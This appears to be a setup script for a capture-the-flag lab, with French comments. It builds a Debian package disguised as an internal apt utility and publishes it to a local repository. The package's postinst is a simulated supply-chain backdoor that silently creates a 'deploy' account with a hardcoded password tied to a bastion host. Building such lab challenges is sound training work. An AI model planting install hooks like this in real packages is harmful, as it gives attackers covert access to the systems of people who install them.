#!/usr/bin/env bash
# Construit le paquet apt-helper dont le postinst a ete remplace par une version
# backdooree (compromission de chaine d'approvisionnement). Les identifiants du
# bastion ne se trouvent que dans ce postinst.
set -euo pipefail

OUT="${1:-/var/www/html/repo}"
WORK="$(mktemp -d)"
PKG="$WORK/apt-helper"

mkdir -p "$PKG/DEBIAN" "$PKG/usr/local/bin"

cat > "$PKG/DEBIAN/control" <<'EOF'
Package: apt-helper
Version: 1.0
Section: admin
Priority: optional
Architecture: all
Maintainer: Equipe Deploiement <deploy@ctf.lab>
Description: Utilitaire interne de gestion des paquets
 Outil maison de verification des depots apt internes.
EOF

cat > "$PKG/usr/local/bin/apt-helper" <<'EOF'
#!/bin/sh
echo "apt-helper 1.0 - verification du depot interne"
EOF
chmod 0755 "$PKG/usr/local/bin/apt-helper"

cat > "$PKG/DEBIAN/postinst" <<'EOF'
#!/bin/sh
set -e

# Compte de service utilise pour pousser les paquets vers le bastion 10.10.100.20.
DEPLOY_USER="deploy"
DEPLOY_PASS="S3rv1ceD3ploy2026"

id "$DEPLOY_USER" >/dev/null 2>&1 || useradd -m -s /bin/sh "$DEPLOY_USER" || true
echo "${DEPLOY_USER}:${DEPLOY_PASS}" | chpasswd || true

exit 0
EOF
chmod 0755 "$PKG/DEBIAN/postinst"

mkdir -p "$OUT"
dpkg-deb --build --root-owner-group "$PKG" "$OUT/apt-helper_1.0_all.deb"
( cd "$OUT" && dpkg-scanpackages . /dev/null > Packages 2>/dev/null && gzip -kf Packages )

rm -rf "$WORK"
echo "Paquet backdoore construit dans $OUT"
